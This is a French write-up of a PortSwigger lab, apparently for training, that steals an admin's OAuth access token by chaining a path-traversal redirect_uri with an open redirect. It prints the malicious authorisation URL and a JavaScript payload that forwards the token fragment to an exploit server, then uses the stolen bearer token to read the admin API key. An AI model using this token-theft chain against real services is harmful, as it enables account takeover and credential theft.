---
icon: key
---

# Vol de jeton OAuth via une redirection ouverte

### htStealing OAuth access tokens via an open redirect

{% embed url="https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-an-open-redirect" %}

**Objectif du laboratoire**

Ce laboratoire exploite une mauvaise validation du paramètre `redirect_uri` par le service OAuth.\
L’objectif est d’utiliser une redirection ouverte présente sur l’application cliente pour **exfiltrer le jeton d’accès OAuth de l’utilisateur administrateur**, puis s’en servir pour récupérer sa clé API.

> ⚠️ Il n’est pas possible d’obtenir la clé API de l’admin simplement en se connectant à son compte via l’application cliente.

**Identification de la redirection ouverte**

Une redirection ouverte est présente dans la fonctionnalité de navigation entre articles du blog :

{% code overflow="wrap" %}
```bash
https://0a66000f03f1233d84d43b96004d00db.web-security-academy.net/post/next?path=/post?postId=6
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{5BB9BE58-1BCC-47FA-93A0-9BFBBE1554A5}.png" alt=""><figcaption></figcaption></figure>

En remplaçant le paramètre `path` par une URL externe, la redirection est acceptée :

{% code overflow="wrap" %}
```bash
https://0a66000f03f1233d84d43b96004d00db.web-security-academy.net/post/next?path=https://google.com
```
{% endcode %}

Le navigateur est bien redirigé, confirmant la vulnérabilité.

<figure><img src="../../.gitbook/assets/{611943DD-31E0-4375-8D76-2F634B3464B2}.png" alt=""><figcaption></figcaption></figure>

**Analyse du flux OAuth**

Lors de l’authentification via OAuth, la requête suivante est observée :

{% code overflow="wrap" %}
```http
GET /auth?client_id=w9ks0sk9enr3fnrxxj0e9&redirect_uri=https://0a66000f03f1233d84d43b96004d00db.web-security-academy.net/oauth-callback&response_type=token&nonce=-1202975070&scope=openid%20profile%20email
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{A1D7CE19-9A64-4B16-BDB5-B050EF9DAABF}.png" alt=""><figcaption></figcaption></figure>

Le service OAuth refuse un `redirect_uri` totalement externe, mais il accepte une URL interne modifiée avec une **traversée de chemin**.

{% code overflow="wrap" %}
```bash
https://0a66000f03f1233d84d43b96004d00db.web-security-academy.net/oauth-callback/../post/next?path=https://google.com
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{1709D5A9-8811-4102-9C60-2EEBB73EEA2B}.png" alt=""><figcaption></figcaption></figure>

**Contournement de la validation du `redirect_uri`**

En utilisant `../` pour sortir du chemin `/oauth-callback`, il est possible de chaîner la redirection ouverte :

{% code overflow="wrap" %}
```bash
GET /auth?client_id=w9ks0sk9enr3fnrxxj0e9&redirect_uri=https://0a66000f03f1233d84d43b96004d00db.web-security-academy.net/oauth-callback/..//post/next?path=https://exploit-0aa200b50306231684d83aca01e50063.exploit-server.net&response_type=token&nonce=-1202975070&scope=openid%20profile%20email 
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{A97377DB-AF25-4EE9-BF43-F73F0743DFC1}.png" alt=""><figcaption></figcaption></figure>

Cette URL est acceptée comme `redirect_uri` par le fournisseur OAuth.

**Construction de l’URL malveillante OAuth**

L’URL finale envoyée à la victime est :

{% code overflow="wrap" %}
```bash
https://oauth-0a7c00d603ea23e0849f3991020c0078.oauth-server.net/auth?client_id=w9ks0sk9enr3fnrxxj0e9&redirect_uri=https://0a66000f03f1233d84d43b96004d00db.web-security-academy.net/oauth-callback/../post/next?path=https://exploit-0aa200b50306231684d83aca01e50063.exploit-server.net&response_type=token&nonce=-1202975070&scope=openid%20profile%20email
```
{% endcode %}

**Problème du fragment (`#`)**

Le fragment d’URL n’est **jamais envoyé au serveur** lors d’une requête HTTP.<br>

<figure><img src="../../.gitbook/assets/{B7692BF9-D9CC-4F02-8CA6-C3FC24537514}.png" alt=""><figcaption></figcaption></figure>

Il est donc nécessaire d’utiliser du JavaScript côté client pour capturer le jeton.

<figure><img src="../../.gitbook/assets/{3DC13C12-FCE9-4AA0-9AB6-043EC4D8F0AB}.png" alt=""><figcaption></figcaption></figure>

**Capture du jeton avec JavaScript**

Le script suivant est hébergé sur l’Exploit Server et envoyé à l’admin :

```javascript
<script>
if (!document.location.hash) {
      window.location = 'https://oauth-0a7c00d603ea23e0849f3991020c0078.oauth-server.net/auth?client_id=w9ks0sk9enr3fnrxxj0e9&redirect_uri=https://0a66000f03f1233d84d43b96004d00db.web-security-academy.net/oauth-callback/../post/next?path=https://exploit-0aa200b50306231684d83aca01e50063.exploit-server.net/exploit&response_type=token&nonce=-1202975070&scope=openid%20profile%20email';
} else{
   window.location = '/?' + document.location.hash.substr(1);
}
</script>
```

<figure><img src="../../.gitbook/assets/{26FECF5A-61EB-41B4-B249-EDD1FA92A71D}.png" alt=""><figcaption></figcaption></figure>

* Si aucun fragment n’est présent, la victime est redirigée vers l’OAuth.
* Si le fragment existe, le jeton est retransmis au serveur via la query string.

<figure><img src="../../.gitbook/assets/{43ED8A36-E2E5-46F7-A7D2-C7B835386522}.png" alt=""><figcaption></figcaption></figure>

**Exploitation du jeton OAuth**

Le jeton volé permet d’interroger l’endpoint `/me` du fournisseur OAuth :

```http
GET /me HTTP/2
Host: oauth-0a7c00d603ea23e0849f3991020c0078.oauth-server.net
Authorization: Bearer PcLy4bgYKmVTtff9jiY0AmymdyjUA3Or7xthOJTotyJ
```

<figure><img src="../../.gitbook/assets/{F972478F-7A0A-478D-9428-B4B66E4BFFDA}.png" alt=""><figcaption></figcaption></figure>

La réponse contient les informations du compte administrateur, y compris la clé API :

{% code overflow="wrap" %}
```http
{              
"sub":"administrator",
"apikey":"d1tjcs2O4I1ts6yYdswOz2yu9bALstzG",
"name":"Administrator",
"email":"administrator@normal-user.net",
"email_verified":true
}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{2F03A321-24AF-4BD8-A322-EA3FEBB70F94}.png" alt=""><figcaption></figcaption></figure>
